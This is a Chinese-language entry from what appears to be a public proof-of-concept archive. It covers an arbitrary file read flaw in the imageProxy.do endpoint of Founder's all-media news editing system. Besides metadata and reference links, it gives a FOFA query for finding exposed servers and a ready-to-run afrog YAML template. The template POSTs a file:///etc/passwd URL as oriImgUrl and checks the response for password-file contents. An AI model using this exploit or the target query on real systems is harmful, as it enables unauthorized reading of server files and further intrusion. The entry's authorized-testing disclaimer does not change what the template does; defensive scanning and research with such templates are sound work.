---
title: 'founder-image-proxy-do-fileread: 方正畅享全媒体新闻采编系统 imageProxy.do 任意文件读取'
cve: ''
severity: 高危
type: ''
vendor: 方正
product: 方正畅享全媒体新闻采编系统
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/founder-image-proxy-do-fileread.yaml
biupoc_url: https://poc.biu.life/ti/UPFvN9hOl1qRrkk1JFC-KcPfKCrSTa1yyrMz_-_TD5N0WhYn1N1z0JVYsET2e7n8qrG8SZ7tG0eMUXotuQqAx4gwPpJrO-0kOgVeit2KnEO-pJV2s8As6WzW-2Wb8IeTfAdSR1_02uJ-RZmkDHi7I5L6HWE5sNmC6xr8e41DoOxw6A
references:
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E6%96%B9%E6%AD%A3%E5%85%A8%E5%AA%92%E4%BD%93/%E6%96%B9%E6%AD%A3%E7%95%85%E4%BA%AB%E5%85%A8%E5%AA%92%E4%BD%93%E6%96%B0%E9%97%BB%E9%87%87%E7%BC%96%E7%B3%BB%E7%BB%9FimageProxy.do%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/3585143.html
- https://cn-sec.com/archives/3836006.html
- https://cn-sec.com/archives/3735936.html
- https://blog.csdn.net/jd_cx/article/details/148267538
- https://github.com/laoa1573/wy876/blob/main/wpoc/%E6%96%B9%E6%AD%A3%E5%85%A8%E5%AA%92%E4%BD%93/%E6%96%B9%E6%AD%A3%E7%95%85%E4%BA%AB%E5%85%A8%E5%AA%92%E4%BD%93%E6%96%B0%E9%97%BB%E9%87%87%E7%BC%96%E7%B3%BB%E7%BB%9FimageProxy.do%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://www.secevery.com/toBugInfo?id=1875330020312662017
- https://cve.imfht.com/detail/CVE-2025-2116?lang=en
- https://zhuanlan.zhihu.com/p/1932214870562047555
---

# founder-image-proxy-do-fileread: 方正畅享全媒体新闻采编系统 imageProxy.do 任意文件读取

> 数据来源：[BiuPoC](https://poc.biu.life/ti/UPFvN9hOl1qRrkk1JFC-KcPfKCrSTa1yyrMz_-_TD5N0WhYn1N1z0JVYsET2e7n8qrG8SZ7tG0eMUXotuQqAx4gwPpJrO-0kOgVeit2KnEO-pJV2s8As6WzW-2Wb8IeTfAdSR1_02uJ-RZmkDHi7I5L6HWE5sNmC6xr8e41DoOxw6A) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：方正畅享全媒体新闻采编系统
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

方正畅享全媒体新闻采编系统 imageProxy.do 接口存在任意文件读取漏洞，攻击者通过构造特定请求可读取服务器上的敏感信息。fofa: app="FOUNDER-全媒体采编系统"

## PoC

```yaml
id: founder-image-proxy-do-fileread

info:
  name: 方正畅享全媒体新闻采编系统 imageProxy.do 任意文件读取
  author: zan8in
  severity: high
  verified: true
  description: |-
    方正畅享全媒体新闻采编系统 imageProxy.do 接口存在任意文件读取漏洞，攻击者通过构造特定请求可读取服务器上的敏感信息。
    fofa: app="FOUNDER-全媒体采编系统"
  tags: 方正,方正畅享全媒体新闻采编系统,fileread
  created: 2025/03/10

rules:
  r0:
    request:
      method: POST
      path: /newsedit/outerfotobase/imageProxy.do
      body: oriImgUrl=file:///etc/passwd
    expression: response.status == 200 &&  "root:.*?:[0-9]*:[0-9]*:".bmatches(response.body)
expression: r0()
```

独立文件：[`pocs/2025/2025_founder-image-proxy-do-fileread-方正畅享全媒体新闻采编系统-imageproxy-do-任意文件读取.yaml`](../../pocs/2025/2025_founder-image-proxy-do-fileread-方正畅享全媒体新闻采编系统-imageproxy-do-任意文件读取.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/founder-image-proxy-do-fileread.yaml
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E6%96%B9%E6%AD%A3%E5%85%A8%E5%AA%92%E4%BD%93/%E6%96%B9%E6%AD%A3%E7%95%85%E4%BA%AB%E5%85%A8%E5%AA%92%E4%BD%93%E6%96%B0%E9%97%BB%E9%87%87%E7%BC%96%E7%B3%BB%E7%BB%9FimageProxy.do%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/3585143.html
- https://cn-sec.com/archives/3836006.html
- https://cn-sec.com/archives/3735936.html
- https://blog.csdn.net/jd_cx/article/details/148267538
- https://github.com/laoa1573/wy876/blob/main/wpoc/%E6%96%B9%E6%AD%A3%E5%85%A8%E5%AA%92%E4%BD%93/%E6%96%B9%E6%AD%A3%E7%95%85%E4%BA%AB%E5%85%A8%E5%AA%92%E4%BD%93%E6%96%B0%E9%97%BB%E9%87%87%E7%BC%96%E7%B3%BB%E7%BB%9FimageProxy.do%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://www.secevery.com/toBugInfo?id=1875330020312662017
- https://cve.imfht.com/detail/CVE-2025-2116?lang=en
- https://zhuanlan.zhihu.com/p/1932214870562047555
